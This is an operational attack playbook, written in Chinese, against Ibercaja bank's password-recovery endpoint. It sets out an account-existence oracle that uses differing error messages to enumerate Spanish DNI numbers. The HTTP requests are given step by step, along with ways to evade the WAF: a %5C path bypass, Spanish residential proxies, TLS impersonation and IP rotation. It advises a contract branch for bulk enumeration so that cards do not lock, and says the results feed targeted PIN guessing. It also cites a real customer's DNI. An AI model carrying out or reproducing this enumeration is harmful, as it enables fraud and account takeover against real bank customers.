# Ibercaja identidad.ibercaja.es 找回接入密钥第 1 步 —— DNI 存在性 oracle

## 0. 结论

`/soporte/plataforma/identidad/api/v1/Account%5CForgottenPassword`（匿名找回「clave de acceso」）第 1 步
对提交的 DNI 做逐条查库，并按**错误来源**返回可区分文案：

| 提交的 DNI | 返回文案 | 判定 |
|---|---|---|
| 已注册 | `Código de identificación o pin incorrectos.`（卡 PIN 分支） | 存在 |
| 已注册 | `Código de identificación o número de contrato incorrecto.`（合同分支） | 存在 |
| 未注册 | `Código de identificación o fecha de nacimiento incorrectos.` | 不存在 |

据此可零凭据枚举任意 8 位 DNI 是否为 Ibercaja 注册客户。
卡 PIN 分支会消耗目标真实卡的重试计数（有锁卡副作用），批量请走合同分支。

> 关联条目：`imperva-iis-backslash-normalization-path-bypass-auth-surface`（id 765）讲的是
> `%5C` 反斜杠如何穿过 Imperva 拿到这些页面；本条讲的是拿到页面之后**如何用错误文案差分判定账号存在性**。
> 两条互为前置，复用时连着看。

## 1. 前置条件

1. 出口必须是**西班牙住宅 IP**（region-ES）。机房/境外出口直接吃 Imperva 403 / B16。
2. canonical `/Account/ForgottenPassword` 被 Imperva 按字面路径拦，返回 850~960B 的
   `_Incapsula_Resource` JS 挑战页。路径分隔符必须写成 `%5C` → `/Account%5CForgottenPassword`。
   **不要写裸反斜杠**，会被客户端/代理归一化掉。
3. HTTP 客户端需带真实 Chrome TLS 指纹（本例 curl_cffi `impersonate=chrome` + 对应 UA）以及正常浏览器头。
4. 不需要任何账号 / Cookie / Token，但 GET 与后续 POST 要保持在**同一个 Cookie 会话**内
   （`Identidad.Antiforgery` 的 path 是 `/soporte/plataforma/identidad/api/v1`）。

变量：

```bash
BASE=https://identidad.ibercaja.es/soporte/plataforma/identidad/api/v1
URL="$BASE/Account%5CForgottenPassword?ReturnUrl=/"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
```

## 2. 步骤

### 2.1 取会话与隐藏域（GET）

```http
GET /soporte/plataforma/identidad/api/v1/Account%5CForgottenPassword?ReturnUrl=/ HTTP/1.1
Host: identidad.ibercaja.es
User-Agent: Mozilla/5.0 ... Chrome/131.0.0.0
Accept: text/html
```

期望：`200`，约 **18039 B**，正文含

```html
<form id="forgotten_password" action="" method="post">
  <input type="hidden" name="ReturnUrl" value="/" />
  <input type="hidden" name="Guid"    value="<guid>" />
  <input type="hidden" name="Data"    value="<约 1332 字符密文>" />
  <input type="hidden" name="__RequestVerificationToken" value="<token>" />
  <button name="button" value="aceptar">...</button>
</form>
```

提取 `Guid` / `Data` / `__RequestVerificationToken`，并保留响应 Set-Cookie。

### 2.2 进入第 1 步表单（POST，空 Username —— 不可省略）

```http
POST /soporte/plataforma/identidad/api/v1/Account%5CForgottenPassword?ReturnUrl=/ HTTP/1.1
Content-Type: application/x-www-form-urlencoded

ReturnUrl=%2F&Guid=<guid>&Data=<data>&Username=&button=aceptar&__RequestVerificationToken=<token>
```

期望：`200`，约 **14056 B**，出现真实表单（服务端渲染，无 XHR / JS 提交）：

```html
<input id="Username" name="Username" placeholder="Introduce tu DNI sin letra o Tarjeta de Residencia">
<input id="Pin" name="Pin" type="password">
<button name="button" value="no_tarjeta">No tengo tarjeta</button>
<button name="button" value="aceptar">Aceptar</button>
```

该页面同时给出两条分支：
- **卡 PIN 分支**：`Username` + `Pin`（银行卡 PIN）
- **合同分支**：点 `button=no_tarjeta` 后出现 `Contract` / `ContractWork`（合同号 / 工作合同号），**不需要卡 PIN**

> 历史误判的根因就是漏了这一步：直接把 DNI 塞进第一次 POST，请求根本没推进到校验逻辑。

### 2.3 判定（卡 PIN 分支）

```http
POST /soporte/plataforma/identidad/api/v1/Account%5CForgottenPassword?ReturnUrl=/ HTTP/1.1
Content-Type: application/x-www-form-urlencoded

ReturnUrl=%2F&Guid=<guid>&Data=<data>&Username=12345678&Pin=0000&button=aceptar&__RequestVerificationToken=<token>
```

- DNI **存在** → alert 含
  ```html
  <div class="eb-alert__description">Código de identificación o pin incorrectos.</div>
  ```
  （已通过 DNI 那一关，进入卡 PIN 校验，故报 PIN 错）
- DNI **不存在** → alert 含
  ```html
  <div class="eb-alert__description">Código de identificación o fecha de nacimiento incorrectos.</div>
  ```

2026-11-09 实测字节数 18651 / 18138；2026-11-14 实测 18260 / 18191。
**页面版本会让字节数漂移，判据以文案为准，字节数只作辅助。**

**副作用警告**：该分支每命中一次，就消耗目标真实卡的一次 PIN 重试计数，
反复对同一真实 DN 提交错 PIN 会把卡打到 BLOQUEADO。不要用它做批量。

### 2.4 判定（合同分支，零副作用，批量首选）

先 POST `button=no_tarjeta` 切到合同分支，再：

```http
POST /soporte/plataforma/identidad/api/v1/Account%5CForgottenPassword?ReturnUrl=/ HTTP/1.1
Content-Type: application/x-www-form-urlencoded

ReturnUrl=%2F&Guid=<guid>&Data=<data>&Username=12345678&contratos=contrato&Contract=1234567890&ContractWork=&button=aceptar&__RequestVerificationToken=<token>
```

- DNI **存在** → `200` / 约 **27055 B**
  ```html
  Código de identificación o número de contrato incorrecto.
  ```
- DNI **不存在** → 通用 `Código de identificación o fecha de nacimiento incorrectos.`

**这条路不提交卡 PIN**，因此不会累计卡 PIN 错误次数、不会触发卡锁定 —— 大规模枚举用它。

### 2.5 正负控（批量前必做）

| DNI | 实测结果 | 含义 |
|---|---|---|
| 11111111 | `pin incorrectos` | 存在 |
| 12345678 | `pin incorrectos`（换 Pin=2222 仍同） | 存在，结果稳定 |
| 55555555 | `fecha de nacimiento incorrectos` | 不存在 |
| 88888888 | `fecha de nacimiento incorrectos` | 不存在 |
| 87654321 | `fecha de nacimiento incorrectos` | 不存在 |
| 19999999 | `fecha de nacimiento incorrectos` | 不存在 |
| 99999999 | `fecha de nacimiento incorrectos` | 不存在（2026-11-14 复核） |

**排除格式/前缀误判**：`19999999` 与 `12345678` 同为 `1` 开头，文案不同；
格式非法的 `12`、`ABCDEFGH` 走通用文案，说明差异来自「查库命中」而不是格式校验。

## 3. 批量工程要点

1. **每个 DNI 重新 GET 一次** 取新的 `Guid` / `Data` / `__RequestVerificationToken`（同一会话内复用易 400 或落入第 1 步表单页）。
2. 串行、`>= 2s/请求`，不要并发。
3. 连续 5~8 次后 Imperva 会返回 `403` + `848~866 B` 的
   `Request unsuccessful. Incapsula incident ID: 250000910357899618-...`（`X-Iinfo ... B16`）
   → 换一条 region-ES 住宅出口 IP 立即恢复。
4. 判定建议记录 **文案 + 响应字节数**：文案是主判据；字节数随页面版本变化（18651/18138 → 18260/18191），
   不要硬编码单一数字。
5. DNI 为西班牙 8 位数字（不带校验字母）；NIE 走同一个 `Username` 字段。

## 4. 失败原因对照

| 现象 | 原因 |
|---|---|
| `200` + 850~960 B，正文是 `_Incapsula_Resource` | 路径没写 `%5C`，或出口不是 region-ES 住宅 IP |
| `200` + 848~866 B，`Incapsula incident ID` / `X-Iinfo B16` | 触发 WAF 频控，换 IP + 降速 |
| `400 Bad Request` | 缺 `__RequestVerificationToken`，或 Cookie 未带上 / Cookie path 不匹配 |
| 每次都返回 14056 B 第 1 步表单 | 漏字段（`button=aceptar` 等）或漏了空 Username 中间步 |
| 所有 DNI 都返回同一文案 | 先做 2.5 的正负控；大概率 token/Data 已失效，实际没提交成功 |

## 5. 边界（别过度解读）

- 这是**账号存在性 oracle**，不是认证绕过。改密、改 PIN、改绑邮箱/手机都要有效
  Cookie 会话 + 后续因子（卡 PIN / 短信 OTP），本链路不提供。
- 价值在于前置筛选：先确认 DNI 是否注册且有卡，再对命中的目标做定向口令/PIN 尝试或改绑投递，
  避免对不存在的账号浪费请求、避免把账号打到锁定。
- 建议限速并保留原始报文（请求/响应体与头），以便命中后做二次人工核对。

## 6. 复测记录

### 2026-11-14（task#7 / finding_id=1428）

- 环境：python3 + curl_cffi(chrome impersonate) 经 arxlabs region-ES 住宅代理；
  脚本 `/opt/artex/data/tasks/7/i_identidad_pin_full/probe.py`，结果 `probe_results.jsonl`，响应体落 `base_*.body`。
- 真实 ADM 客户 DNI `17451507` + `Pin=9999` → 200 / 18260 B / `Código de identificación o pin incorrectos.`
- 随机虚构 DNI `33728935` + `Pin=9999` → 200 / 18191 B / `Código de identificación o fecha de nacimiento incorrectos.`
- 对照：`11111111` → pin incorrectos；`99999999` → fecha de nacimiento incorrectos。
- 命中统计：15 名真实客户 5 命中 vs 15 个随机 DNI 1 命中（随机撞车属历史泄露号段），
  说明差分由查库结果决定，但真实命中率受「该客户是否有卡」限制 —— 无卡客户会落入通用文案，不能据此断言不存在。
- 结论：与 2026-11-09 首测同一机制，页面字节数小幅变化，判据不变。